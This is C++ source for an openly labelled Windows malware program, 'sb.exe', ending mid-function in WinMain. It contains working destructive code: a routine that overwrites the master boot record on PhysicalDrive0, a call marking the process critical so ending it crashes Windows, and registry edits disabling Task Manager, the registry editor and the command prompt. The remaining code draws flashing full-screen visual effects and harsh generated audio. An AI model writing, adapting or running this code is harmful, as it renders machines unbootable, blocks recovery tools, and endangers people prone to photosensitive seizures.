// sb2.0.cpp : malware
//

#include <windows.h>
//#include <tchar.h>
//#include <ctime>
//#include <iostream>
//#include <windowsx.h>
#pragma comment(lib, "winmm.lib")
//#pragma comment(lib,"Msimg32.lib")
#include <math.h>
//#include <time.h>
#include "bootrec.h"
#define M_PI   3.14159265358979323846264338327950288
typedef NTSTATUS(NTAPI* NRHEdef)(NTSTATUS, ULONG, ULONG, PULONG, ULONG, PULONG);
typedef NTSTATUS(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef union _RGBQUAD {
	COLORREF rgb;
	struct {
		BYTE r;
		BYTE g;
		BYTE b;
		BYTE Reserved;
	};
}_RGBQUAD, * PRGBQUAD;
typedef struct
{
	FLOAT h;
	FLOAT s;
	FLOAT l;
} HSL;

namespace Colors
{
	//These HSL functions was made by Wipet, credits to him!
	//OBS: I used it in 3 payloads

	//Btw ArTicZera created HSV functions, but it sucks unfortunatelly
	//So I didn't used in this malware.

	HSL rgb2hsl(RGBQUAD rgb)
	{
		HSL hsl;

		BYTE r = rgb.rgbRed;
		BYTE g = rgb.rgbGreen;
		BYTE b = rgb.rgbBlue;

		FLOAT _r = (FLOAT)r / 255.f;
		FLOAT _g = (FLOAT)g / 255.f;
		FLOAT _b = (FLOAT)b / 255.f;

		FLOAT rgbMin = min(min(_r, _g), _b);
		FLOAT rgbMax = max(max(_r, _g), _b);

		FLOAT fDelta = rgbMax - rgbMin;
		FLOAT deltaR;
		FLOAT deltaG;
		FLOAT deltaB;

		FLOAT h = 0.f;
		FLOAT s = 0.f;
		FLOAT l = (FLOAT)((rgbMax + rgbMin) / 2.f);

		if (fDelta != 0.f)
		{
			s = l < .5f ? (FLOAT)(fDelta / (rgbMax + rgbMin)) : (FLOAT)(fDelta / (2.f - rgbMax - rgbMin));
			deltaR = (FLOAT)(((rgbMax - _r) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaG = (FLOAT)(((rgbMax - _g) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaB = (FLOAT)(((rgbMax - _b) / 6.f + (fDelta / 2.f)) / fDelta);

			if (_r == rgbMax)      h = deltaB - deltaG;
			else if (_g == rgbMax) h = (1.f / 3.f) + deltaR - deltaB;
			else if (_b == rgbMax) h = (2.f / 3.f) + deltaG - deltaR;
			if (h < 0.f)           h += 1.f;
			if (h > 1.f)           h -= 1.f;
		}

		hsl.h = h;
		hsl.s = s;
		hsl.l = l;
		return hsl;
	}

	RGBQUAD hsl2rgb(HSL hsl)
	{
		RGBQUAD rgb;

		FLOAT r = hsl.l;
		FLOAT g = hsl.l;
		FLOAT b = hsl.l;

		FLOAT h = hsl.h;
		FLOAT sl = hsl.s;
		FLOAT l = hsl.l;
		FLOAT v = (l <= .5f) ? (l * (1.f + sl)) : (l + sl - l * sl);

		FLOAT m;
		FLOAT sv;
		FLOAT fract;
		FLOAT vsf;
		FLOAT mid1;
		FLOAT mid2;

		INT sextant;

		if (v > 0.f)
		{
			m = l + l - v;
			sv = (v - m) / v;
			h *= 6.f;
			sextant = (INT)h;
			fract = h - sextant;
			vsf = v * sv * fract;
			mid1 = m + vsf;
			mid2 = v - vsf;

			switch (sextant)
			{
			case 0:
				r = v;
				g = mid1;
				b = m;
				break;
			case 1:
				r = mid2;
				g = v;
				b = m;
				break;
			case 2:
				r = m;
				g = v;
				b = mid1;
				break;
			case 3:
				r = m;
				g = mid2;
				b = v;
				break;
			case 4:
				r = mid1;
				g = m;
				b = v;
				break;
			case 5:
				r = v;
				g = m;
				b = mid2;
				break;
			}
		}

		rgb.rgbRed = (BYTE)(r * 255.f);
		rgb.rgbGreen = (BYTE)(g * 255.f);
		rgb.rgbBlue = (BYTE)(b * 255.f);

		return rgb;
	}
}
int red, green, blue;
bool ifcolorblue = false, ifblue = false;
COLORREF Hue(int length) { //Credits to Void_/GetMBR
	if (red != length) {
		red < length; red++;
		if (ifblue == true) {
			return RGB(red, 0, length);
		}
		else {
			return RGB(red, 0, 0);
		}
	}
	else {
		if (green != length) {
			green < length; green++;
			return RGB(length, green, 0);
		}
		else {
			if (blue != length) {
				blue < length; blue++;
				return RGB(0, length, blue);
			}
			else {
				red = 0; green = 0; blue = 0;
				ifblue = true;
			}
		}
	}
}
COLORREF RndRGB() {
	int clr = rand() % 5;
	if (clr == 0) return RGB(255, 0, 0);
	if (clr == 1) return RGB(0, 255, 0);
	if (clr == 2) return RGB(0, 0, 255);
	if (clr == 3) return RGB(255, 0, 255);
	if (clr == 4) return RGB(255, 255, 0);
	return RGB(0, 0, 0);
}
DWORD WINAPI MBRWiper(LPVOID lpParam) {
	HANDLE hDrive = CreateFileW(
		L"\\\\.\\PhysicalDrive0",
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_EXISTING,
		FILE_FLAG_WRITE_THROUGH,
		NULL
	);

	if (hDrive == INVALID_HANDLE_VALUE) {
		return GetLastError();
	}

	DWORD bytesReturned = 0;

	SetFilePointer(hDrive, 0, NULL, FILE_BEGIN);

	DWORD bytesWritten = 0;
	BOOL success = WriteFile(
		hDrive,
		MasterBootRecord,
		sizeof(MasterBootRecord),
		&bytesWritten,
		NULL
	);

	DWORD result = (success && bytesWritten == sizeof(MasterBootRecord)) ? 0 : GetLastError();

	return 0;
}
typedef VOID(_stdcall* RtlSetProcessIsCritical) (
	IN BOOLEAN        NewValue,
	OUT PBOOLEAN OldValue,
	IN BOOLEAN     IsWinlogon);

BOOL EnablePriv(LPCWSTR lpszPriv) //enable Privilege
{
	HANDLE hToken;
	LUID luid;
	TOKEN_PRIVILEGES tkprivs;
	ZeroMemory(&tkprivs, sizeof(tkprivs));

	if (!OpenProcessToken(GetCurrentProcess(), (TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY), &hToken))
		return FALSE;

	if (!LookupPrivilegeValue(NULL, lpszPriv, &luid)) {
		CloseHandle(hToken); return FALSE;
	}

	tkprivs.PrivilegeCount = 1;
	tkprivs.Privileges[0].Luid = luid;
	tkprivs.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

	BOOL bRet = AdjustTokenPrivileges(hToken, FALSE, &tkprivs, sizeof(tkprivs), NULL, NULL);
	CloseHandle(hToken);
	return bRet;
}

BOOL ProcessIsCritical()
{
	HANDLE hDLL;
	RtlSetProcessIsCritical fSetCritical;

	hDLL = LoadLibraryA("ntdll.dll");
	if (hDLL != NULL)
	{
		EnablePriv(SE_DEBUG_NAME);
		(fSetCritical) = (RtlSetProcessIsCritical)GetProcAddress((HINSTANCE)hDLL, "RtlSetProcessIsCritical");
		if (!fSetCritical) return 0;
		fSetCritical(1, 0, 0);
		return 1;
	}
	else
		return 0;
}
DWORD WINAPI icon(LPVOID lpParam) {
	int w = GetSystemMetrics(SM_CXSCREEN);
	int h = GetSystemMetrics(SM_CYSCREEN);

	int xf = 0;
	int yf = 0;
	int signX = 15;
	int signY = 5;

	int radius = 100;
	double angle = 0;
	int x, y;
	int centerX, centerY;

	int origX = (w / 4) - (radius / 2);
	int origY = (h / 4) - (radius / 2);

	HICON hQuestionIcon = LoadIcon(NULL, IDI_WARNING);
	int icon_x = GetSystemMetrics(SM_CXICON);
	int icon_y = GetSystemMetrics(SM_CYICON);

	while (1) {
		HDC hdc = GetDC(HWND_DESKTOP);

		xf += signX;
		yf += signY;

		centerX = origX - (w / 4);
		centerY = origY - (h / 4);
		x = static_cast<int>(cos(angle) * radius) + centerX;
		y = static_cast<int>(sin(angle) * radius) + centerY;

		for (INT i = 64; i > 8; i -= 8) {
			int drawX = (50 + x - i + xf) - icon_x;
			int drawY = (50 + y - i + yf) - icon_y;

			DrawIconEx(hdc, drawX, drawY, hQuestionIcon, 5 * icon_x, 5 * icon_y, 0, NULL, DI_NORMAL);
		}

		angle = fmod(angle + M_PI / radius, M_PI * radius);

		if (yf <= 0) {
			signY = 5;
		}
		if (xf <= 0) {
			signX = 15;
		}
		if (yf >= h) {
			signY = -5;
		}
		if (xf >= w) {
			signX = -15;
		}

		ReleaseDC(HWND_DESKTOP, hdc);
		Sleep(10);
	}
	return 1;
}
DWORD WINAPI GDI(LPVOID lpParam) {
	HDC desk = GetDC(0); HWND wnd = GetDesktopWindow();
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	double angle = 0;
	while (1) {
		desk = GetDC(0);
		HBRUSH brush = CreateSolidBrush(RGB(rand() % 128, rand() % 128, rand() % 128));
		SelectObject(desk, brush);
		for (float i = 0; i < sw + sh; i += 0.99f) {
			int a = sin(angle) * 20;
			BitBlt(desk, 0, i, sw, 1, desk, a, i, SRCCOPY);
			BitBlt(desk, 0, i, sw, 1, desk, a, i, SRCCOPY);
			BitBlt(desk, i, 0, 1, sh, desk, i, a, SRCCOPY);
			BitBlt(desk, i, 0, 1, sh, desk, i, a, SRCCOPY);
			angle += M_PI / 40;
			DeleteObject(&i); DeleteObject(&a);
		}
		DeleteObject(brush);
		ReleaseDC(wnd, desk);
		DeleteDC(desk); DeleteObject(&sw); DeleteObject(&sh); DeleteObject(&angle);
		Sleep(10);
	}
}
DWORD WINAPI rgbtrain(LPVOID lpParam) {
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	while (1) {
		HDC hdc = GetDC(0);
		HBRUSH brush = CreateHatchBrush(rand() % 7, RGB(rand() % 255, rand() % 255, rand() % 255));
		SelectObject(hdc, brush);
		BitBlt(hdc, 0, 0, w, h, hdc, 0, 30, 0x1900ac010e);
		BitBlt(hdc, 0, 0, w, h, hdc, 0, -h + 30, 0x1900ac010e);
		DeleteObject(brush);
		ReleaseDC(0, hdc);
	}
}
DWORD WINAPI shader1(LPVOID lpvd)
{
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int screenWidth = GetSystemMetrics(SM_CXSCREEN);
	int screenHeight = GetSystemMetrics(SM_CYSCREEN);
	BITMAPINFO bmi = { 0 };
	HBITMAP bmp;
	bmi.bmiHeader.biSize = sizeof(bmi);
	bmi.bmiHeader.biWidth = screenWidth;
	bmi.bmiHeader.biHeight = screenHeight;
	bmi.bmiHeader.biPlanes = 1;
	bmi.bmiHeader.biBitCount = 32;
	bmi.bmiHeader.biCompression = BI_RGB;
	RGBQUAD* rgbquad = NULL;
	bmp = CreateDIBSection(hdc, &bmi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);
	ReleaseDC(NULL, hdc);

	int i = 0;
	while (1)
	{
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, screenWidth, screenHeight, hdc, 0, 0, screenWidth, screenHeight, SRCCOPY);

		for (int x = 0; x < screenWidth; x++)
		{
			for (int y = 0; y < screenHeight; y++)
			{
				int index = y * screenWidth + x;
				float nx = (x - screenWidth / 2.0f) / 100.0f;
				float ny = (y - screenHeight / 2.0f) / 100.0f;
				int fx = (int)(cbrt((x * x + 1) * (y * y + 1)) + sin(nx + ny) * 200.0f + cos(nx - ny) * 200.0f);

				RGBQUAD rgbquadCopy = rgbquad[index];
				auto hslcolor = Colors::rgb2hsl(rgbquadCopy);
				hslcolor.h = fmod(fx / 400.f + (x + y) / (float)screenHeight * .2f, 1.f);
				rgbquad[index] = Colors::hsl2rgb(hslcolor);
			}
		}
		i++;
		StretchBlt(hdc, 0, 0, screenWidth, screenHeight, hdcCopy, 0, 0, screenWidth, screenHeight, SRCCOPY);
		ReleaseDC(NULL, hdc);
		Sleep(10);
	}
	return 0x08;
}
DWORD WINAPI shader2(LPVOID lpParam) {
	HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
	INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	BITMAPINFO bmi = { 0 };
	PRGBQUAD rgbScreen = { 0 };
	bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
	bmi.bmiHeader.biBitCount = 32;
	bmi.bmiHeader.biPlanes = 1;
	bmi.bmiHeader.biWidth = w;
	bmi.bmiHeader.biHeight = h;
	HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
	SelectObject(hdcMem, hbmTemp);
	for (;;) {
		hdcScreen = GetDC(0);
		BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
		for (INT i = 0; i < w * h; i++) {
			INT x = i % w, y = i / w;
			rgbScreen[i].rgb += x + y;
		}
		BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
		ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
	}
}
DWORD WINAPI shader3(LPVOID lpParam) {
	HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
	INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	BITMAPINFO bmi = { 0 };
	PRGBQUAD rgbScreen = { 0 };
	bmi.bmiHeader.biSize = sizeof(BITMAPINFO);
	bmi.bmiHeader.biBitCount = 32;
	bmi.bmiHeader.biPlanes = 1;
	bmi.bmiHeader.biWidth = w;
	bmi.bmiHeader.biHeight = h;
	HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
	SelectObject(hdcMem, hbmTemp);
	for (;;) {
		hdcScreen = GetDC(0);
		BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);
		for (INT i = 0; i < w * h; i++) {
			INT x = i % w, y = i / w;
			rgbScreen[i].rgb += x ^ y;
		}
		BitBlt(hdcScreen, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
		ReleaseDC(NULL, hdcScreen); DeleteDC(hdcScreen);
	}
}
DWORD WINAPI hexagon(LPVOID lpParam) {
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	int signX = 1;
	int signY = 1;
	int incrementor = 10;
	int x = 10;
	int y = 10;

	double rotationAngle = 0.0;
	int hue = 0;

	while (1) {
		HDC hdc = GetDC(0);
		x += incrementor * signX;
		y += incrementor * signY;
		int centerX = x + 50;
		int centerY = y + 50;
		int radius = 50;
		POINT hexagonPoints[6];
		for (int i = 0; i < 6; ++i) {
			double angle = 2.0 * M_PI * i / 6 + rotationAngle;
			hexagonPoints[i].x = centerX + static_cast<int>(radius * cos(angle));
			hexagonPoints[i].y = centerY + static_cast<int>(radius * sin(angle));
		}

		HBRUSH brush = CreateHatchBrush(HS_DIAGCROSS, RGB(hue, 0, 0));
		SelectObject(hdc, brush);

		HPEN pen = CreatePen(PS_SOLID, 2, RGB(0, 0, 0));
		SelectObject(hdc, pen);

		Polygon(hdc, hexagonPoints, 6);

		DeleteObject(brush);
		DeleteObject(pen);

		rotationAngle += 0.05;
		hue = (hue + 5) % 255;

		if (centerY >= GetSystemMetrics(SM_CYSCREEN)) {
			signY = -1;
		}
		if (centerX >= GetSystemMetrics(SM_CXSCREEN)) {
			signX = -1;
		}
		if (centerY <= 0) {
			signY = 1;
		}
		if (centerX <= 0) {
			signX = 1;
		}
		Sleep(10);
		ReleaseDC(0, hdc);
	}
}
DWORD WINAPI payload5(LPVOID lpParam) {
	HDC hdc = GetDC(0);
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	int rx;
	for (int i = 0;; i++) {
		hdc = GetDC(0);
		rx = rand() % sw;
		BitBlt(hdc, rx, 10, 100, sh, hdc, rx, 0, SRCINVERT);
		BitBlt(hdc, rx, -10, -100, sh, hdc, rx, 0, SRCINVERT);
		ReleaseDC(0, hdc);
		if ((rand() % 100 + 1) % 67 == 0) InvalidateRect(0, 0, 0);
	}
}
DWORD WINAPI shader4(LPVOID lParam) {
	HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	BITMAPINFO bmi = { 0 };
	PRGBQUAD rgbScreen = { 0 };
	float radius = 37.4f; double angle = 0;
	bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
	bmi.bmiHeader.biBitCount = 32;
	bmi.bmiHeader.biPlanes = 1;
	bmi.bmiHeader.biWidth = w;
	bmi.bmiHeader.biHeight = h;
	HBITMAP hbmTemp = CreateDIBSection(hdcScreen, &bmi, NULL, (void**)&rgbScreen, NULL, NULL);
	SelectObject(hdcMem, hbmTemp);
	ReleaseDC(0, hdcScreen);

	for (;;) {
		hdcScreen = GetDC(0);
		BitBlt(hdcMem, 0, 0, w, h, hdcScreen, 0, 0, SRCCOPY);

		int timeShift = GetTickCount() / 10;

		for (int i = 0; i < w * h; i++) {
			int x = i % w, y = i / w;
			if ((x * y) % 2 == 0) {
				int hue = (timeShift + (x + y) / 4) % 360;
				float hf = hue / 60.0f;
				int sector = (int)hf;
				float f = hf - sector;
				BYTE q = (BYTE)(255 * (1.0f - f));
				BYTE t = (BYTE)(255 * f);
				DWORD rainbowColor = 0;

				switch (sector) {
				case 0: rainbowColor = RGB(0, t, 255); break;
				case 1: rainbowColor = RGB(0, 255, q); break;
				case 2: rainbowColor = RGB(t, 255, 0); break;
				case 3: rainbowColor = RGB(255, q, 0); break;
				case 4: rainbowColor = RGB(255, 0, t); break;
				default: rainbowColor = RGB(q, 0, 255); break;
				}

				rgbScreen[i].rgb ^= rainbowColor;
			}
		}

		float x = cos(angle) * radius, y = sin(angle) * radius;
		BitBlt(hdcScreen, 0, 0, w, h, hdcMem, (int)x, (int)y, SRCCOPY);
		ReleaseDC(NULL, hdcScreen);
		angle = fmod(angle + M_PI / radius, M_PI * 2);
		Sleep(10);
	}
}
DWORD WINAPI textout1(LPVOID lpvd)
{
	int x = GetSystemMetrics(0); int y = GetSystemMetrics(1);
	LPCSTR text1 = 0;
	while (1)
	{
		HDC hdc = GetDC(0);
		SetBkMode(hdc, 0);
		text1 = "sb.exe";
		SetTextColor(hdc, RGB(0, 0, 255));
		HFONT font = CreateFontA(43, 32, rand() % 3600, rand() % 3600, FW_EXTRALIGHT, 0, 0, 0, ANSI_CHARSET, 0, 0, 0, 0, "Baby Kruffy");
		SelectObject(hdc, font);
		TextOutA(hdc, rand() % x, rand() % y, text1, strlen(text1));
		DeleteObject(font);
		ReleaseDC(0, hdc);
		Sleep(1);
	}
}
DWORD WINAPI HatchBrush(LPVOID lpParam) {
	HDC hdc = 0;
	int sx = 0, sy = 0;
	while (1) {
		hdc = GetWindowDC(GetDesktopWindow());
		sx = GetSystemMetrics(SM_CXSCREEN);
		sy = GetSystemMetrics(SM_CYSCREEN);
		HBRUSH brush = CreateHatchBrush(rand() % 7, RGB(rand() % 225, rand() % 225, rand() % 225));
		HBRUSH oldBrush = (HBRUSH)SelectObject(hdc, brush);
		PatBlt(hdc, 0, 0, sx, sy, 0x999999);
		SelectObject(hdc, oldBrush);
		DeleteObject(brush);
		ReleaseDC(GetDesktopWindow(), hdc);
		Sleep(10);
	}
	return 0;
}
DWORD WINAPI invcc(LPVOID lpParam) {
	int sw = GetSystemMetrics(0), sh = GetSystemMetrics(1);
	while (1) {
		HDC hdc = GetDC(0);
		int x = rand() % sw;
		int y = rand() % sh;
		int w = rand() % 180 + 20;
		int h = rand() % 180 + 20;
		int type = rand() % 7;
		HRGN rgn = NULL;

		if (type == 0) {
			rgn = CreateEllipticRgn(x, y, x + w, y + h);
		}
		else if (type == 1) {
			rgn = CreateRectRgn(x, y, x + w, y + h);
		}
		else if (type == 2) {
			rgn = CreateRoundRectRgn(x, y, x + w, y + h, rand() % 50 + 10, rand() % 50 + 10);
		}
		else {
			int sides = (type == 3) ? 3 : (type == 4) ? 5 : (type == 5) ? 6 : 8;
			POINT pts[8];
			int radius = w / 2;
			double offset = (rand() % 360) * 3.14159265 / 180.0;
			for (int i = 0; i < sides; i++) {
				double angle = offset + i * 2.0 * 3.14159265 / sides;
				pts[i].x = x + (int)(radius * cos(angle));
				pts[i].y = y + (int)(radius * sin(angle));
			}
			rgn = CreatePolygonRgn(pts, sides, WINDING);
		}

		if (rgn) {
			InvertRgn(hdc, rgn);
			DeleteObject(rgn);
		}
		ReleaseDC(0, hdc);
		Sleep(rand() % 25);
	}
	return 0;
}
DWORD WINAPI thing(LPVOID lpParam)
{
	POINT wPt[3];
	RECT wRect;
	while (1)
	{
		HDC hdc = GetDC(0);
		HDC hdcMem = CreateCompatibleDC(hdc);
		int sw = GetSystemMetrics(0);
		int sh = GetSystemMetrics(1);
		HBITMAP bm = CreateCompatibleBitmap(hdc, sw, sh);
		SelectObject(hdcMem, bm);
		GetWindowRect(GetDesktopWindow(), &wRect);
		int c = 10;
		wPt[0].x = wRect.left + rand() % 11 - 5;
		wPt[0].y = wRect.top + rand() % 21 - 10;
		wPt[1].x = wRect.right + rand() % 21 - 10;
		wPt[1].y = wRect.top + rand() % 41 - 20;
		wPt[2].x = wRect.left + c - rand() % 21 - c;
		wPt[2].y = wRect.bottom - c + rand() % 21 - c;
		PlgBlt(hdcMem, wPt, hdc, wRect.left, wRect.top, wRect.right - wRect.left, wRect.bottom - wRect.top, 0, 0, 0);
		HBRUSH brush = CreateHatchBrush(rand() % 7, RGB(rand() % 255, rand() % 255, rand() % 255));
		SelectObject(hdc, brush);
		BitBlt(hdc, rand() % 20, rand() % 20, sw, sh, hdcMem, rand() % 20, rand() % 20, 0x123456);
		DeleteObject(brush);
		DeleteDC(hdcMem);
		DeleteObject(bm);
		ReleaseDC(0, hdc);
	}
}

DWORD WINAPI textout2(LPVOID lpvd)
{
	int x = GetSystemMetrics(0); int y = GetSystemMetrics(1);
	LPCSTR text1 = 0;
	while (1)
	{
		HDC hdc = GetDC(0);
		SetBkMode(hdc, 0);
		text1 = "sb.exe";
		SetTextColor(hdc, RGB(0, 0, 255));
		HFONT font = CreateFontA(43, 32, rand() % 3600, rand() % 3600, FW_EXTRALIGHT, 0, 0, 0, ANSI_CHARSET, 0, 0, 0, 0, "Webdings");
		SelectObject(hdc, font);
		TextOutA(hdc, rand() % x, rand() % y, text1, strlen(text1));
		DeleteObject(font);
		ReleaseDC(0, hdc);
		Sleep(1);
	}
}
VOID WINAPI sound1() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[8000 * 30];
	for (DWORD t = 0; t < 8000 * 30; ++t)
		buffer[t] = static_cast<char>(t ^ t >> ((t >> 15 | t % 16 * t >> 3) & 5 * t >> 11));
	WAVEHDR header = { buffer, 8000 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}

VOID WINAPI sound2() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[11025 * 30];
	for (DWORD t = 0; t < 11025 * 30; ++t)
		buffer[t] = static_cast<char>(t << 9 | t >> 2 | t >> 8 & t * t) * (t);
	WAVEHDR header = { buffer, 11025 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}

VOID WINAPI sound3() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[8000 * 30];
	for (DWORD t = 0; t < 8000 * 30; ++t)
		buffer[t] = static_cast<char>(t * t / (1 + (t >> 9 & t >> 8)) & 128);
	WAVEHDR header = { buffer, 8000 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}

VOID WINAPI sound4() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 13000, 13000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[13000 * 30];
	for (DWORD t = 0; t < 13000 * 30; ++t)
		buffer[t] = static_cast<char>(((t * (t >> 8 & t >> 4) >> (t >> 16)) & 255));
	WAVEHDR header = { buffer, 13000 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}

VOID WINAPI sound5() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 13000, 13000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[13000 * 30];
	for (DWORD t = 0; t < 13000 * 30; ++t)
		buffer[t] = static_cast<char>((t + ((t >> 4 & t >> 8) ^ t >> 10)));
	WAVEHDR header = { buffer, 13000 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}

VOID WINAPI sound6() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 13000, 13000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[13000 * 30];
	for (DWORD t = 0; t < 13000 * 30; ++t)
		buffer[t] = static_cast<char>(t << 9 | t >> 2 | t >> 8 & t * t) * (t + t >> 8);
	WAVEHDR header = { buffer, 12000 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}

VOID WINAPI sound7() {
	HWAVEOUT hWaveOut = 0;
	WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 16000, 16000, 1, 8, 0 };
	waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL);
	char* buffer = new char[16000 * 30];
	for (DWORD t = 0; t < 16000 * 30; ++t)
		buffer[t] = static_cast<char>(t << 9 | t >> 2 | t >> 8 & t * t) * (t + t >> 8 | t * t << 5 | t - t << 1 | t * t + 5);
	WAVEHDR header = { buffer, 16000 * 30, 0, 0, 0, 0, 0, 0 };
	waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));
	Sleep(30000);
	waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
	waveOutClose(hWaveOut);
	delete[] buffer;
}
void DisableSystemTools()
{
	HKEY hKey;
	DWORD value = 1;

	if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS)
	{
		RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
		RegSetValueExW(hKey, L"DisableRegistryTools", 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
		RegCloseKey(hKey);
	}

	if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Policies\\Microsoft\\Windows\\System", 0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS)
	{
		RegSetValueExW(hKey, L"DisableCMD", 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
		RegCloseKey(hKey);
	}
}
int CALLBACK WinMain(
	HINSTANCE hInstance, HINSTANCE hPrevInstance,
	LPSTR     lpCmdLine, int       nCmdShow
)
{
	if (MessageBoxW(NULL, L"This is a Malware, Run?", L"sb.exe by pangey1", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
	{
		ExitProcess(0);
	}
	else
	{
		if (MessageBoxW(NULL, L"Are you sure? It will overwrite the boot record and it contains flashing lights - NOT for epilepsy", L"F̷i̷n̸a̴l̴ ̴W̸a̴r̸n̷i̸n̷g̷ - sb.exe", MB_YESNO | MB_ICONEXCLAMATION) == IDNO)
		{
			ExitProcess(0);
		}
		else
		{
			DisableSystemTools();
			ProcessIsCritical();
			CreateThread(0, 0, MBRWiper, 0, 0, 0);
			//CreateThread(0, 0, fakeerror, 0, 0, 0);
			HANDLE thread1 = CreateThread(0, 0, rgbtrain, 0, 0, 0);
